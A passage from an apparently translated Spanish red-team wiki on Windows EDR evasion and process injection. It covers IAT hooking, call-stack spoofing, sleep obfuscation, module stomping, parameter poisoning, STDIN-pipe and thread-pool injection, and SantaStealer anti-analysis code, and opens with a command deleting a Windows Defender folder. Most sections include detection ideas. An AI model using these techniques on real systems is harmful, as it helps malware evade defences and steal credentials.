rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> Ten en cuenta que esta técnica no permite escalar privilegios por sí sola; requiere derechos de administrador.

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>Hooking de API/IAT + suplantación de la pila de llamadas con PIC (al estilo de Crystal Kit)

Los equipos rojos pueden trasladar la evasión en tiempo de ejecución fuera del implante de C2 y al propio módulo objetivo mediante el hooking de su tabla de direcciones de importación (IAT) y el enrutamiento de API seleccionadas a través de código independiente de la posición (PIC) controlado por el atacante. Esto generaliza la evasión más allá de la reducida superficie de API que ofrecen muchos kits (p. ej., CreateProcessA) y extiende las mismas protecciones a los BOF y las DLL posteriores a la explotación.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

Enfoque de alto nivel
- Prepara un bloque PIC junto al módulo objetivo mediante un cargador reflectivo (antepuesto o complementario). El PIC debe ser autónomo e independiente de la posición.
- A medida que se carga la DLL del host, recorre su IMAGE_IMPORT_DESCRIPTOR y modifica las entradas de la IAT correspondientes a las importaciones objetivo (p. ej., CreateProcessA/W, CreateThread, LoadLibraryA/W, VirtualAlloc) para que apunten a wrappers PIC ligeros.
- Cada wrapper PIC ejecuta las técnicas de evasión antes de hacer una llamada de cola a la dirección de la API real. Entre las técnicas de evasión habituales se incluyen:
  - Enmascarar/desenmascarar la memoria alrededor de la llamada (p. ej., cifrar regiones del beacon, cambiar RWX→RX y modificar los nombres/permisos de las páginas) y restaurarla después de la llamada.
  - Suplantación de la pila de llamadas: construye una pila benigna y transfiere el control a la API objetivo para que el análisis de la pila de llamadas resuelva los marcos esperados.<sup>[[9]](#references)</sup>
- Para garantizar la compatibilidad, exporta una interfaz que permita a un script de Aggressor (o equivalente) registrar qué API se deben interceptar para Beacon, los BOF y las DLL posteriores a la explotación.

Por qué usar hooking de IAT en este caso
- Funciona con cualquier código que utilice la importación interceptada, sin modificar el código de la herramienta ni depender de Beacon para redirigir API específicas.
- Abarca las DLL posteriores a la explotación: interceptar LoadLibrary* permite capturar cargas de módulos (p. ej., System.Management.Automation.dll, clr.dll) y aplicar las mismas técnicas de enmascaramiento/evasión de la pila a sus llamadas de API.
- Permite volver a usar de forma fiable comandos posteriores a la explotación que crean procesos frente a detecciones basadas en la pila de llamadas, mediante wrappers para CreateProcessA/W.

Esquema mínimo de hooking de IAT (pseudocódigo de C/C++ para x64)
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
Notas
- Aplica el parche después de las reubicaciones/ASLR y antes del primer uso de la importación. Los cargadores reflectivos como TitanLdr/AceLdr demuestran cómo interceptar durante DllMain del módulo cargado.
- Mantén los wrappers pequeños y compatibles con PIC; resuelve la API real mediante el valor original de la IAT que capturaste antes del parche o mediante LdrGetProcedureAddress.
- Usa transiciones de RW → RX para el PIC y evita dejar páginas con permisos de escritura y ejecución.

Stub de suplantación de la pila de llamadas
- Los stubs PIC al estilo de Draugr construyen una cadena de llamadas falsa (direcciones de retorno dentro de módulos benignos) y luego transfieren el control a la API real.
- Esto elude las detecciones que esperan pilas canónicas de Beacon/BOF al llamar a API sensibles.
- Combínalo con técnicas de recorte de pila o de apilamiento para situarte dentro de los marcos esperados antes del prólogo de la API.

Integración operativa
- Antepon el cargador reflectivo a las DLL post-ex para que el PIC y los hooks se inicialicen automáticamente al cargar la DLL.
- Usa un script de Aggressor para registrar las API objetivo, de modo que Beacon y los BOF se beneficien de forma transparente de la misma ruta de evasión, sin cambios en el código.

Consideraciones de detección/DFIR
- Integridad de la IAT: entradas que se resuelven en direcciones que no pertenecen a imágenes (heap/anónimas); verificación periódica de los punteros de importación.
- Anomalías en la pila: direcciones de retorno que no pertenecen a imágenes cargadas; transiciones abruptas a PIC que no pertenece a una imagen; ascendencia incoherente de RtlUserThreadStart.
- Telemetría del cargador: escrituras en proceso en la IAT, actividad temprana de DllMain que modifica los thunks de importación y regiones RX inesperadas creadas durante la carga.
- Evasión de la carga de imágenes: si se intercepta LoadLibrary*, supervisa las cargas sospechosas de ensamblados de automatización/CLR correlacionadas con eventos de enmascaramiento de memoria.

Componentes básicos y ejemplos relacionados
- Cargadores reflectivos que realizan parches en la IAT durante la carga (p. ej., TitanLdr, AceLdr)
- Hooks de enmascaramiento de memoria (p. ej., simplehook) y PIC de recorte de pila (stackcutting)
- Stubs de suplantación de la pila de llamadas de PIC (p. ej., Draugr)


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>Hooks de la IAT en tiempo de importación + ofuscación del sueño (Crystal Palace/PICO)

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>Hooks de la IAT en tiempo de importación mediante un PICO residente

Si controlas un cargador reflectivo, puedes interceptar las importaciones **durante** `ProcessImports()`, reemplazando el puntero `GetProcAddress` del cargador por un resolver personalizado que compruebe primero los hooks:<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- Crea un **PICO residente** (objeto PIC persistente) que sobreviva después de que el PIC transitorio del cargador se libere.
- Exporta una función `setup_hooks()` que sobrescriba el resolver de importaciones del cargador (p. ej., `funcs.GetProcAddress = _GetProcAddress`).
- En `_GetProcAddress`, omite las importaciones por ordinal y usa una búsqueda de hooks basada en hash, como `__resolve_hook(ror13hash(name))`. Si hay un hook, devuélvelo; de lo contrario, delega en el `GetProcAddress` real.
- Registra los destinos de los hooks en tiempo de enlace con entradas de Crystal Palace `addhook "MODULE$Func" "hook"`. El hook sigue siendo válido porque reside dentro del PICO residente.

Esto permite la **redirección de la IAT en tiempo de importación** sin parchear la sección de código de la DLL cargada después de la carga.

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>Forzar importaciones interceptables cuando el destino usa recorrido del PEB

Los hooks en tiempo de importación solo se activan si la función está realmente en la IAT del destino. Si un módulo resuelve las API mediante un recorrido del PEB y un hash (sin entrada de importación), fuerza una importación real para que la ruta `ProcessImports()` del cargador la detecte:

- Sustituye la resolución de exportaciones mediante hash (p. ej., `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`) por una referencia directa como `&WaitForSingleObject`.
- El compilador emite una entrada IAT, lo que permite la interceptación cuando el cargador reflectivo resuelve las importaciones.

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>Ofuscación del sueño/inactividad al estilo Ekko sin parchear `Sleep()`

En lugar de parchear `Sleep`, intercepta las **primitivas reales de espera/IPC** que usa el implante (`WaitForSingleObject(Ex)`, `WaitForMultipleObjects`, `ConnectNamedPipe`). Para esperas largas, envuelve la llamada en una cadena de ofuscación al estilo Ekko que cifra la imagen en memoria durante la inactividad:<sup>[[31]](#references)[[27]](#references)</sup>

- Usa `CreateTimerQueueTimer` para programar una secuencia de devoluciones de llamada que invoquen `NtContinue` con marcos `CONTEXT` preparados.
- Cadena típica (x64): establece la imagen como `PAGE_READWRITE` → cifra con RC4 mediante `advapi32!SystemFunction032` toda la imagen asignada → realiza la espera bloqueante → descifra con RC4 → **restablece los permisos de cada sección** recorriendo las secciones PE → indica que se completó.
- `RtlCaptureContext` proporciona una plantilla `CONTEXT`; clónala en varios marcos y establece los registros (`Rip/Rcx/Rdx/R8/R9`) para invocar cada paso.

Detalle operativo: devuelve “éxito” para las esperas largas (p. ej., `WAIT_OBJECT_0`) para que el llamador continúe mientras la imagen está enmascarada. Este patrón oculta el módulo a los escáneres durante los periodos de inactividad y evita la clásica firma de “`Sleep()` parcheado”.

Ideas de detección (basadas en telemetría)
- Ráfagas de devoluciones de llamada de `CreateTimerQueueTimer` que apuntan a `NtContinue`.
- Uso de `advapi32!SystemFunction032` en búferes grandes, contiguos y del tamaño de una imagen.
- Una llamada a `VirtualProtect` para un rango grande, seguida de la restauración personalizada de permisos por sección.

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>Registro de CFG en tiempo de ejecución para gadgets de ofuscación del sueño

En objetivos con CFG habilitado, el primer salto indirecto a un gadget en mitad de una función, como `jmp [rbx]` o `jmp rdi`, suele provocar el fallo del proceso con `STATUS_STACK_BUFFER_OVERRUN`, porque el gadget no está presente en los metadatos CFG del módulo. Para mantener activas las cadenas al estilo Ekko/Kraken dentro de procesos reforzados:<sup>[[30]](#references)</sup>

- Registra todos los destinos indirectos usados por la cadena con `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` y entradas `CFG_CALL_TARGET_VALID`.
- Para direcciones dentro de imágenes cargadas (`ntdll`, `kernel32`, `advapi32`), `MEMORY_RANGE_ENTRY` debe comenzar en la **base de la imagen** y abarcar el **tamaño completo de la imagen**.
- Para regiones asignadas manualmente/PIC/alteradas, usa en su lugar la **base de asignación** y el tamaño de la asignación.
- Marca no solo el gadget de distribución, sino también las exportaciones a las que se llega indirectamente (`NtContinue`, `SystemFunction032`, `VirtualProtect`, `GetThreadContext`, `SetThreadContext`, llamadas al sistema de espera/evento) y cualquier sección ejecutable controlada por el atacante que vaya a convertirse en destino indirecto.

Esto convierte las cadenas de sueño estilo ROP/JOP, que «solo funcionan en procesos sin CFG», en una primitiva reutilizable para `explorer.exe`, navegadores, `svchost.exe` y otros puntos de conexión compilados con `/guard:cf`.

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>Suplantación de pila segura para CET en subprocesos inactivos

La sustitución completa de `CONTEXT` es llamativa y puede fallar en sistemas CET Shadow Stack, porque un `Rip` suplantado debe seguir coincidiendo con la pila sombra del hardware. Un patrón más seguro para enmascarar el sueño es:<sup>[[30]](#references)</sup>

- Elige otro subproceso del mismo proceso y lee los límites de pila de su `NT_TIB`/TEB (`StackBase`, `StackLimit`) mediante `NtQueryInformationThread`.
- Haz una copia de seguridad del TEB/TIB real del subproceso actual.
- Captura el contexto real del hilo en reposo con `GetThreadContext`.
- Copia **solo** el `Rip` real al contexto falsificado y deja intacto el estado de `Rsp`/pila falsificado.
- Durante el intervalo de reposo, copia el `NT_TIB` del hilo falsificado al TEB actual para que los rastreadores de pila desenrollen dentro de un rango de pila legítimo.
- Una vez finalizada la espera, restaura el TIB y el contexto originales del hilo.

Esto conserva un puntero de instrucción coherente con CET y, a la vez, engaña a los rastreadores de pila de EDR que confían en los metadatos de pila del TEB para validar el desenrollado.

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>Alternativa basada en APC: Kraken Mask

Si el despacho de la cola de temporizadores está demasiado marcado por firmas, la misma secuencia de reposo, cifrado, suplantación y restauración puede ejecutarse desde un hilo auxiliar suspendido mediante APC encoladas:<sup>[[27]](#references)</sup>

- Crea un hilo auxiliar con `NtTestAlert` como punto de entrada.
- Encola marcos `CONTEXT`/APC preparados con `NtQueueApcThread` y procésalos con `NtAlertResumeThread`.
- Almacena el estado de la cadena en el montón en lugar de en la pila auxiliar para evitar agotar la pila predeterminada de 64 KB del hilo.
- Usa `NtSignalAndWaitForSingleObject` para señalar atómicamente el evento de inicio y bloquear el hilo.
- Suspende el hilo principal antes de restaurar el TIB/contexto (`NtSuspendThread` → restaurar → `NtResumeThread`) para reducir la ventana de carrera en la que un escáner podría detectar una pila restaurada a medias.

Esto sustituye la firma `CreateTimerQueueTimer` + `NtContinue` por una firma de hilo auxiliar/APC, sin cambiar los objetivos de enmascaramiento RC4 y suplantación de pila.

Ideas adicionales de detección
- `NtSetInformationVirtualMemory` con `VmCfgCallTargetInformation` poco antes de los periodos de reposo, las esperas o el despacho de APC.
- `GetThreadContext`/`SetThreadContext` alrededor de `WaitForSingleObject(Ex)`, `NtWaitForSingleObject`, `NtSignalAndWaitForSingleObject` o `ConnectNamedPipe`.
- `NtQueryInformationThread` seguido de escrituras directas en los límites de la pila del TEB/TIB del hilo actual.
- Cadenas `NtQueueApcThread`/`NtAlertResumeThread` que llegan indirectamente a `SystemFunction032`, `VirtualProtect` o auxiliares de restauración de permisos de secciones.
- Uso repetido de firmas breves de gadgets, como `FF 23` (`jmp [rbx]`) o `FF E7` (`jmp rdi`), como pivotes de despacho dentro de módulos firmados.


## <span class="translation-source-anchor" id="precision-module-stomping"></span>Manipulación precisa de módulos

La manipulación de módulos ejecuta cargas útiles desde la sección **`.text` de una DLL ya asignada dentro del proceso de destino** , en lugar de asignar memoria ejecutable privada evidente o cargar una DLL sacrificable nueva. El destino de sobrescritura debe ser una **imagen cargada respaldada por disco** cuyo espacio de código pueda alojar la carga útil sin corromper rutas de código que el proceso aún necesite.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>Selección fiable del destino

La manipulación ingenua de módulos comunes como `uxtheme.dll` o `comctl32.dll` es poco fiable: puede que la DLL no esté cargada en el proceso remoto y una región de código demasiado pequeña hará que el proceso se bloquee. Un flujo de trabajo más fiable es:

1. Enumera los módulos del proceso objetivo y mantén una **lista de inclusión solo con nombres** de las DLL ya cargadas.
2. Primero, compila la carga útil y anota su **tamaño exacto en bytes**.
3. Analiza las DLL candidatas en el disco y compara **`.text` `Misc_VirtualSize`** de la sección PE con el tamaño de la carga útil. Esto importa más que el tamaño del archivo porque refleja el tamaño de la sección ejecutable **cuando se asigna en memoria**.
4. Analiza la **tabla de direcciones de exportación (EAT)** y elige el RVA de una función exportada como desplazamiento inicial para sobrescribir.
5. Calcula el **radio de impacto**: si la carga útil supera el límite de la función seleccionada, sobrescribirá las exportaciones adyacentes ubicadas después de ella en memoria.

Herramientas auxiliares de reconocimiento y selección habituales:

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

Notas operativas
- Da preferencia a las DLL **ya cargadas** en el proceso remoto para evitar la telemetría asociada a `LoadLibrary` y a cargas inesperadas de imágenes.
- Da preferencia a las exportaciones que la aplicación objetivo rara vez ejecuta; de lo contrario, las rutas de código normales podrían alcanzar los bytes sobrescritos antes o después de crear el hilo.
- Los implantes grandes suelen requerir cambiar la inserción de shellcode de una cadena literal a un **inicializador entre llaves de una matriz de bytes** para representar correctamente el búfer completo en el código fuente del inyector.

Ideas para la detección
- Escrituras remotas en **páginas ejecutables respaldadas por una imagen** (`MEM_IMAGE`, `PAGE_EXECUTE*`) en lugar de las asignaciones privadas RWX/RX más habituales.
- Puntos de entrada de exportaciones cuyos bytes en memoria ya no coinciden con los del archivo de respaldo en el disco.
- Hilos remotos o cambios de contexto que comienzan a ejecutarse dentro de una exportación de una DLL legítima cuyos primeros bytes se modificaron hace poco.
- Secuencias sospechosas de `VirtualProtect(Ex)` / `WriteProcessMemory` sobre páginas `.text` de una DLL, seguidas de la creación de un hilo.

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Envenenamiento de parámetros del proceso (P3)

El envenenamiento de parámetros del proceso (P3) es una técnica de **inyección de procesos y evasión de EDR** que evita la ruta clásica de escritura remota (`VirtualAllocEx` + `WriteProcessMemory`). En lugar de copiar bytes a un objetivo que ya está en ejecución, aprovecha que Windows **copia determinados parámetros de inicio de `CreateProcessW` al proceso hijo** y los almacena dentro de `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Contenedores que puede envenenar y que copia `CreateProcessW`

Los contenedores útiles son:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (con `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Restricciones prácticas de los contenedores:

- `lpCommandLine` debe apuntar a memoria **escribible** para `CreateProcessW` y tiene un límite de **32.767 caracteres Unicode** , incluido el terminador nulo.
- `lpEnvironment` debe ser un bloque de entorno Unicode formado por cadenas sucesivas `NAME=VALUE\0` y terminado por un `\0` adicional.
- `lpReserved` está reservado oficialmente, por lo que la asignación de `ShellInfo` debe considerarse un detalle de implementación, no un contrato documentado estable.

Esto convierte la creación normal de procesos en la **primitiva de transferencia de carga útil**. El operador crea el proceso secundario con datos de inicio controlados por el atacante y deja que Windows realice la copia entre procesos.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Flujo de búsqueda remota sin API de escritura remota

Una vez creado el proceso secundario, se resuelve el búfer copiado con primitivas de **solo lectura** :

1. `NtQueryInformationProcess(ProcessBasicInformation)` → obtener `PROCESS_BASIC_INFORMATION.PebBaseAddress`
2. Leer el `PEB` remoto
3. Seguir `PEB.ProcessParameters`
4. Leer `RTL_USER_PROCESS_PARAMETERS`
5. Usar el puntero seleccionado:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Flujo mínimo:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Ejecutar el búfer de parámetros copiado

La región de parámetros copiada suele ser `RW`, no ejecutable. Una cadena P3 habitual es:

1. Crear el proceso normalmente (no suspendido)
2. Hacer ejecutable la página de parámetros elegida con `NtProtectVirtualMemory` / `VirtualProtectEx`
3. Reutilizar el identificador del subproceso principal que ya se devolvió en `PROCESS_INFORMATION`
4. Redirigir la ejecución con `NtSetContextThread` (`CONTEXT_CONTROL`, sobrescribir `RIP`)

A diferencia de los flujos clásicos de secuestro de subprocesos, esto **no requiere** `SuspendThread` / `ResumeThread`; el contexto se puede cambiar directamente mediante el identificador del subproceso principal devuelto.

Esto evita varias API que suelen supervisarse para detectar inyecciones:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- a menudo también `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Limitación de bytes nulos y shellcode por etapas

Los tres vehículos son **datos de cadena o similares a una cadena**, por lo que una carga útil sin procesar que contenga `0x00` se trunca durante la transferencia. Una solución práctica es una **primera etapa sin bytes nulos** que reconstruye constantes en tiempo de ejecución y luego carga una segunda etapa arbitraria.

Un patrón sencillo es la síntesis de constantes basada en XOR:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

Esto permite que la primera etapa cree cadenas en la pila, argumentos de API, rutas de DLL o un cargador de shellcode de segunda etapa sin incluir bytes nulos en el parámetro transportado.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>Llamadas a API basadas en la pila desde la primera etapa

Cuando la primera etapa debe llamar a API como `LoadLibraryA`, puede:

- insertar la cadena o el búfer en la pila del proceso de destino
- reservar el **espacio shadow de 32 bytes para x64**
- asignar a `RCX`, `RDX`, `R8`, `R9` constantes o punteros relativos a `RSP`
- mantener `RSP` **alineado a 16 bytes** antes de la llamada

Después, una segunda etapa se puede copiar desde la pila a una asignación `PAGE_READWRITE`, cambiar a `PAGE_EXECUTE_READ` con `VirtualProtect` y saltar a ella, evitando una asignación RWX directa.

### <span class="translation-source-anchor" id="detection-ideas"></span>Ideas para la detección

Oportunidades de detección útiles mencionadas por los autores:

- `VirtualProtectEx` / `NtProtectVirtualMemory` que convierten en ejecutables las **páginas de parámetros del proceso**
- a ese cambio de protección le sigue `SetThreadContext` / `NtSetContextThread`
- lecturas remotas del `PEB` y, después, de `RTL_USER_PROCESS_PARAMETERS`
- valores inusualmente largos o de alta entropía en `lpCommandLine`, `lpEnvironment` o `STARTUPINFO.lpReserved` durante la creación del proceso

### <span class="translation-source-anchor" id="notes"></span>Notas

- P3 es un **truco de transferencia entre procesos**, no una primitiva de ejecución completa por sí solo: el parámetro copiado aún requiere un cambio a permisos de ejecución y un método de redirección de la ejecución.
- Los autores consideraron `RtlCreateProcessReflection` / Dirty Vanity, pero lo descartaron porque internamente recurre a primitivas sospechosas como `NtWriteVirtualMemory` y `NtCreateThreadEx`.

Para entregar una carga útil a un proceso de Windows **existente** mediante descripciones de subprocesos, y luego secuestrar la dirección de retorno de un subproceso en espera, consulta [Inyección mediante nombres de subprocesos y secuestro de subprocesos en espera](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Inyección mediante una tubería de STDIN de la consola

También se puede usar un proceso hijo de consola interactiva como **primitiva de transferencia de carga útil**. El inyector redirige la entrada estándar del proceso hijo a una tubería y envía un marcador seguido del código shell. Una vez que el programa de consola lee los datos en su propia memoria privada, el inyector localiza ese búfer, le asigna permisos de ejecución y redirige un subproceso hijo hacia él. Esto evita `VirtualAllocEx` y `WriteProcessMemory`, pero sigue siendo una inyección de procesos, no una evasión general de EDR.<sup>[[41]](#references)</sup>

Pese a la descripción de «tubería con nombre», la implementación de referencia llama a `CreatePipe`, que crea una **tubería anónima**. Windows implementa las tuberías anónimas mediante objetos de tubería con nombres únicos internamente, pero la prueba de concepto no selecciona ninguna ruta `\\.\pipe\<name>` ni llama a `CreateNamedPipe`. Crea identificadores heredables con un descriptor de seguridad predeterminado, coloca el identificador de lectura en `STARTUPINFO.hStdInput`, establece `STARTF_USESTDHANDLES` e inicia un nuevo proceso hijo con la herencia de identificadores habilitada. Por lo tanto, esta PoC inicia el ejecutable de consola proporcionado; no conecta su canalización a un proceso existente.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Flujo de trabajo de referencia

La implementación utiliza la siguiente secuencia:<sup>[[41]](#references)</sup>

1. Crea pares de canalizaciones anónimas para `STDIN` y `STDOUT` del proceso secundario. Desactiva la herencia en los dos identificadores del proceso principal y cierra en el proceso principal los duplicados del proceso secundario tras crear el proceso.
2. Inicia un ejecutable interactivo, como `netsh.exe` o `nslookup.exe`, con `CREATE_NEW_CONSOLE`. El proceso secundario hereda los identificadores estándar redirigidos.
3. Envía la matriz binaria completa `rawData` con `WriteFile` a través del identificador `STDIN` del proceso principal. El programa de consola consume los bytes y deja una copia en una de sus regiones privadas confirmadas.
4. Recorre el espacio de direcciones del proceso secundario con `VirtualQueryEx`, lee las regiones candidatas `MEM_PRIVATE` con `ReadProcessMemory` y busca el marcador al principio de `rawData`.
5. Cambia el búfer descubierto a `PAGE_EXECUTE_READWRITE` con `VirtualProtectEx`.
6. Identifica el subproceso principal, lo suspende, establece `RIP` en `found_address + 0x19` con `NtSetContextThread` y lo reanuda.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

La implementación proporcionada es específica para x64: modifica `CONTEXT.Rip` y su carga útil integrada es código shell x64. `rawData` empieza con un marcador de 25 bytes, por lo que los bytes ejecutables comienzan en el desplazamiento hexadecimal `0x19`. Al sustituir la carga útil, conserva esa disposición o actualiza conjuntamente el marcador, el vector de búsqueda, el tamaño de la matriz y el desplazamiento de ejecución. Los comentarios del código fuente también enumeran `0x0A`, `0x0D` y `0x1A` como caracteres no válidos. Este flujo de trabajo no modifica el token ni los privilegios del proceso secundario.<sup>[[41]](#references)</sup>

Para ver ejemplos de compilación de cargas útiles y pequeños programas auxiliares nativos, consulta [Cargas útiles C de Windows](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Inyección de DLL mediante una devolución de llamada del grupo de subprocesos, sin código shell (DLLParty)

DLLParty adapta la inyección de grupos de subprocesos al estilo PoolParty para hacer que un trabajador existente del proceso de destino llame a `LoadLibraryA`, en lugar de ejecutar un código auxiliar de devolución de llamada inyectado. Su primitiva de envío es una finalización `TP_DIRECT` encolada en el puerto de finalización de E/S del grupo de destino. Esto no elude los permisos del proceso: la PoC llama a `OpenProcess(PROCESS_ALL_ACCESS)` y necesita memoria de destino con permisos de lectura y escritura, además de identificadores duplicables de la fábrica de trabajadores y del puerto de finalización.<sup>[[46]](#references)[[47]](#references)</sup>

En Windows x64, el trabajador pasa un puntero a su `TP_CALLBACK_INSTANCE` alojada en la pila en `RCX`, el primer argumento de la devolución de llamada. `LoadLibraryA` interpreta ese mismo puntero como un `LPCSTR`. En la ruta probada, `TppWorkerThread` construye el puntero en `RSP+0x178`, mientras que su primera escritura habitual en ese objeto se produce en `RSP+0x1d0`. Por lo tanto, una ruta de DLL terminada en nulo que quepa en este prefijo de 0x58 bytes puede ocupar el inicio de la instancia sin que se sobrescriba antes del envío. Esta es una observación específica de esta compilación, no una garantía documentada del ABI de Windows.<sup>[[46]](#references)[[47]](#references)</sup>

El flujo de trabajo de referencia es el siguiente:<sup>[[46]](#references)[[47]](#references)</sup>

1. Enumera los identificadores del proceso de destino con `NtQuerySystemInformation(SystemHandleInformation)` e identifica `TpWorkerFactory` consultando los tipos de objeto. Duplica un identificador de fábrica de trabajadores y consulta `WorkerFactoryBasicInformation`; `StartParameter` proporciona el `TP_POOL` remoto. Omite las fábricas en las que `TotalWorkerCount == 0`.
2. Leer `TP_POOL.CompletionPort` y recorrer la lista privada de trabajadores del grupo. En la compilación probada de Windows 10 19045 x64 (`ntdll.dll 10.0.19041.4842`), su cabecera está en `pool+0x60`; cada enlace está en `worker+0x10`, por lo que el espacio de la instancia de devolución de llamada en `worker+0x38` equivale a `link+0x28`. La PoC comprueba la alineación de los punteros, la reciprocidad de los enlaces, la propiedad del grupo, los identificadores de subproceso distintos de cero, los nodos repetidos y una cabecera de lista estable.
3. Escribe la ruta de la DLL en **cada** espacio de trabajador recuperado, ya que cualquier trabajador puede consumir la finalización encolada. Coloca un `TP_DIRECT` con `Callback = LoadLibraryA` en la memoria escribible del proceso de destino. La PoC usa `last_slot-0x500` en una pila de trabajador en lugar de `VirtualAllocEx`; ese desplazamiento es experimental y no debe coincidir con datos activos de la pila.
4. Duplica el identificador del puerto de finalización del proceso de destino y llama a `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. La dirección remota de `TP_DIRECT` es la clave de finalización. A continuación, un trabajador existente invoca `LoadLibraryA` con su puntero de instancia de devolución de llamada sobrescrito y carga una DLL a la que el proceso de destino ya puede acceder.

La PoC recibe un PID de destino (`DLLParty.exe <target_pid>`) y usa una ruta de DLL codificada de forma fija en `DLLParty.cpp`; configura una ruta accesible para el proceso de destino antes de compilar un ejecutable x64. También usa la dirección de `LoadLibraryA` de su propio proceso como devolución de llamada remota, por lo que supone que esa dirección es válida en el proceso de destino. El código no comprueba que la longitud de la ruta no supere el prefijo de 0x58 bytes ni que el recorrido de trabajadores haya encontrado un espacio antes de indexar el último elemento. Vuelve a validar los desplazamientos privados, la disposición de la pila y el espacio escribible para la compilación de destino. Omitir `CreateRemoteThreadEx`, el código shell y `VirtualAllocEx` no elimina las escrituras entre procesos ni la telemetría de carga de DLL.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Técnicas de SantaStealer para evadir la detección sin archivos y robar credenciales

SantaStealer (también conocido como BluelineStealer) ilustra cómo los ladrones de información modernos combinan la evasión del antivirus, las técnicas antianálisis y el acceso a credenciales en un único flujo de trabajo.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Restricción por distribución del teclado y demora en el entorno aislado

- Una marca de configuración (`anti_cis`) enumera las distribuciones de teclado instaladas mediante `GetKeyboardLayoutList`. Si encuentra una distribución cirílica, la muestra crea un marcador `CIS` vacío y termina antes de ejecutar los ladrones, lo que garantiza que nunca se active en las regiones excluidas y deja un artefacto útil para la búsqueda de amenazas.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Lógica `check_antivm` por capas

- La variante A recorre la lista de procesos, calcula un hash de cada nombre mediante una suma de comprobación acumulativa personalizada y lo compara con listas de bloqueo integradas para depuradores y entornos aislados; repite la suma de comprobación con el nombre del equipo y comprueba directorios de trabajo como `C:\analysis`.
- La variante B inspecciona propiedades del sistema (número mínimo de procesos y tiempo de actividad reciente), llama a `OpenServiceA("VBoxGuest")` para detectar las adiciones de VirtualBox y realiza comprobaciones de temporización durante las pausas para detectar la ejecución paso a paso. Cualquier coincidencia aborta la ejecución antes de que se inicien los módulos.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Auxiliar sin archivos y carga reflectiva con doble ChaCha20

